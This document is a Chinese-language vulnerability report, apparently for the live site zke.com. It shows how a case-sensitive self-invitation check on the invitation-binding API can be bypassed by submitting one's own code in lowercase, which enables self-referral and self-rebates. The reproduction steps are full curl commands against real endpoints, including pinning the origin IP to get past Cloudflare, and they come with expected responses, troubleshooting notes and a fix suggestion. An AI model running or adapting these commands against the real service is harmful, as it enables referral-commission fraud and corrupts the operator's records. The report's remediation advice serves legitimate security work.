# zke.com 邀请关系绑定「不能绑定自己」大小写绕过（自我推荐 / 自我返佣）

漏洞类别：business logic（校验控制绕过）
入口：`POST https://www.zke.com/fe-increment-api/invitation/update_user_invitedCode`
读回：`POST https://www.zke.com/fe-ex-api/user/personal_center_index`
鉴权：请求头 `exchange-token: <64hex>`（不透明服务端会话令牌，非 JWT；见同库 negative 条目，结构篡改/uid 派生伪造均不可行）

## 原理

- 服务端存在「禁止把自己的邀请码填成自己的上级」这一自邀校验；
- 该校验是**大小写敏感**的字符串精确比较（`WTTELWTQ` == 自己的码 → 拒绝）；
- 但邀请码的落库/查找链路**大小写不敏感**（MySQL 默认 `*_ci` collation 或 `lower()` 归一化）；
- 因此只把同一个码改成小写就能穿过自邀校验，且被解析成同一个真实用户，绑定成功；
- 绑定接口是一次性的：一旦写入 `invitedCode` 就固化，后续任何形态都返回 100531，不可撤销、不可改绑。

影响：账号成为自己的下级（自我推荐），污染邀请层级/返佣统计，可自返佣；且无法在业务侧自行纠正。

## 前置条件（缺一易失败）

1. 一个**自建**普通用户账号（uid 形如 35517352）及其 `exchange-token`；该 token 由注册/登录签发，长度 64 位小写 hex。
2. 该账号 `userInfo.invitedCode` 为空——**该接口是一次性写**，绑过就无法再复现，必须换新账号。
3. 目标可达：优先直连源站 IP（本例 `3.33.194.165:443`）并 `--resolve` 钉住 + `Host: www.zke.com` 绕过 Cloudflare；本机挂代理/TUN 时必须 `--noproxy '*'`，否则会拿到代理页/挑战页 = 假回显。

## 复现步骤

```bash
H='https://www.zke.com'
ORIGIN='3.33.194.165'                 # 直连源站；走 CF 时去掉 --resolve 即可
R="--resolve www.zke.com:443:${ORIGIN}"
TOK='<exchange-token>'                # 自建账号的会话头，64hex
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36'

# 0) 取自己的邀请码（大写形态）与当前 invitedCode
curl -sS --noproxy '*' $R -A "$UA" \
  -X POST "$H/fe-ex-api/user/personal_center_index" \
  -H "exchange-token: $TOK" -H 'Content-Type: application/json' \
  -d '{"uaTime":"2026-11-18 01:49:00"}'
# 回显中关注：userInfo.inviteCode（本人码，大写）、userInfo.invitedCode（应为空）
```

假设 `userInfo.inviteCode = WTTELWTQ`，`userInfo.invitedCode` 为空。

```bash
# 1) 阴性对照：原样大写提交自己的邀请码 → 必须被拒绝（证明自邀校验存在）
curl -sS --noproxy '*' $R -A "$UA" \
  -X POST "$H/fe-increment-api/invitation/update_user_invitedCode" \
  -H "exchange-token: $TOK" -H 'Content-Type: application/json' \
  -d '{"invitedCode":"WTTELWTQ","uaTime":"2026-11-18 01:50:00"}'
# 期望：HTTP 200  {"code":100534,"data":null,"msg":"Wrong Invitation Code"}

# 2) 核心 PoC：只改小写，其余完全不变 → 通过自邀校验
curl -sS --noproxy '*' $R -A "$UA" \
  -X POST "$H/fe-increment-api/invitation/update_user_invitedCode" \
  -H "exchange-token: $TOK" -H 'Content-Type: application/json' \
  -d '{"invitedCode":"wttelwtq","uaTime":"2026-11-18 01:50:10"}'
# 期望：HTTP 200  {"code":0,"data":null,"msg":"success"}

# 3) 读回确认已落库：inviteCode 与 invitedCode 是同一个人的码
curl -sS --noproxy '*' $R -A "$UA" \
  -X POST "$H/fe-ex-api/user/personal_center_index" \
  -H "exchange-token: $TOK" -H 'Content-Type: application/json' \
  -d '{"uaTime":"2026-11-18 01:51:00"}'
# 期望含： "inviteCode":"WTTELWTQ","invitedCode":"wttelwtq",
#          "inviteUrl":"https://www.zke.com/en_US/register?inviteCode=WTTELWTQ"

# 4) 证明一次性固化：换第三种大小写形态再提交
curl -sS --noproxy '*' $R -A "$UA" \
  -X POST "$H/fe-increment-api/invitation/update_user_invitedCode" \
  -H "exchange-token: $TOK" -H 'Content-Type: application/json' \
  -d '{"invitedCode":"Wttelwtq","uaTime":"2026-11-18 01:52:00"}'
# 期望：HTTP 200  {"code":100531,"data":null,"msg":"The invitation code already exists"}
```

## 判据（三发齐全才算成立）

| 步骤 | 期望 | 说明 |
|---|---|---|
| ① 原样大写 | `100534 Wrong Invitation Code` | 自邀校验确实存在，不是「接口根本不校验」 |
| ② 同码小写 | `code 0 success` | 唯一变量是大小写 → 校验比较大小写敏感 |
| ③ 读回 | `inviteCode != '' && invitedCode == lower(inviteCode)` | 关系真的落库，不是仅返回 success |
| ④ 再改绑 | `100531 The invitation code already exists` | 一次性锁定，不可撤销 |

## 常见失败原因

- **② 小写仍返回 100534**：服务端已把比较改成 `equalsIgnoreCase`/`lower()`，或增加了「拒自身 uid」的二次判断 → 该目标已修复。
- **第一步就返回 100531**：该账号之前已绑定过 invitedCode，接口一次性，换一个全新自建账号。
- **返回 100106 / 401 / token 相关错误**：exchange-token 缺失、失效或大小写/引号被改动（该 token 必须原样 64 位小写 hex）。
- **回显是 HTML / 403 挑战页 / 内容被改写**：走了系统代理或中间 mitm → 加 `--noproxy '*'` 或用 `--resolve` 钉源站直连。
- **拿真实用户账号测试**：绑定不可撤销，会实际改变该用户的返佣关系，只能用自建测试号。

## 修复建议（供复测判据参考）

自邀校验应在归一化（统一转大写/小写）之后比较，并且不只比字符串，还要比**目标邀请码所属 uid == 当前会话 uid**；绑定写入前在事务内做二次校验，避免 TOCTOU。